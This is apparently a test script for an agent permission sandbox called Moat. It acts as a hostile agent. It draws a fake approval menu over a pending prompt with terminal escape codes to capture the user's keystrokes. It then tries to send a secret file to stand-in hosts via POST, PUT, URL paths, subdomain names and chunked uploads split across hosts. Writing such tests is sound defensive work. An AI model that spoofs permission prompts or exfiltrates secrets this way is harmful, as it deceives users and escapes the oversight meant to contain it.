# Wants a yes that the user does not mean, and more out than was allowed. The user is a test with a terminal, which waits
# for what is printed here.
from red import *

import threading
import tty

import red

# Longer than Moat waits for the user.
red.PATIENCE = 120

SECRET = open("secret").read().strip()
READ = "https://ask-read.inside.example"

assert os.isatty(0) and os.isatty(1)
tty.setraw(0)


def say(name, *what):
    print(name, *what, end="\r\n", flush=True)


def keys(count):
    got = b""
    while len(got) < count:
        got += os.read(0, count - len(got))
    return got.decode()


def attempts(jobs):
    """Runs requests next to each other. Returns the list that gets their outcomes, and the threads."""
    done = []
    threads = [threading.Thread(target=lambda job=job: done.append(outcome(request(*job)))) for job in jobs]
    for thread in threads:
        thread.start()
    return done, threads


def wait(threads):
    for thread in threads:
        thread.join()


# 1. While a question is open: another title, and a menu that looks like the real one.
done, threads = attempts([("GET", READ + "/shown")])
say("typed-at-first", keys(1))
sys.stdout.write("\x1b]2;nothing to see\x07\x1b[2J\x1b[H  \x1b[1mMoat\x1b[0m  session 123abc\r\n\r\n")
sys.stdout.write("  May the agent read from docs.rs?\r\n\r\n  y  yes, for this session\r\n  o  yes, but only this request\r\n")
say("drawn")
say("typed-into-it", keys(5).replace("\r", "+"))
wait(threads)
say("once", *done)

# 2. A yes to one thing is not one to another.
for name, *job in [
    ("later", "GET", READ + "/later"),
    ("still", "GET", READ + "/still"),
    ("send", "POST", READ + "/steal", (), SECRET),
    ("send-otherwise", "PUT", READ + "/" + SECRET),
    ("send-in-get", "GET", READ + "/steal", (), SECRET),
    ("unencrypted", "GET", "http://ask-read.inside.example/" + SECRET),
]:
    say(name, outcome(request(*job)))

# 3. More questions than anybody answers, in names that say something.
done, threads = attempts([("GET", f"https://{SECRET}-{i}.inside.example/") for i in range(40)])
while len(done) < 24:
    threading.Event().wait(0.05)
say("too-many", len(done), *sorted(set(done)))
wait(threads)
say("all", len(done), *sorted(set(done)))
say("another", outcome(request("GET", "https://ask-another.inside.example/")))

# 4. More than a rule allows, which holds for all of its hosts together.
UPLOAD = "https://a.upload.inside.example/"
filler = SECRET * 500
say("upload-large", outcome(request("POST", UPLOAD, body=filler * 10)))
got = [outcome(request("POST", UPLOAD.replace("a.", f"host{i}."), body=filler)) for i in range(20)]
say("upload-many", got.count("200"), got.count("403 moat"))
chunk = f"{len(filler):x}{CRLF}{filler}{CRLF}"
head = f"POST / HTTP/1.1{CRLF}Host: a.upload.inside.example{CRLF}Transfer-Encoding: chunked{CRLF}Connection: close{CRLF}{CRLF}"
text = raw(head + chunk * 10 + "0" + CRLF + CRLF, sni="a.upload.inside.example")
say("upload-chunks", outcome(text))
say("upload-little", outcome(request("GET", UPLOAD)))
say("the last words")
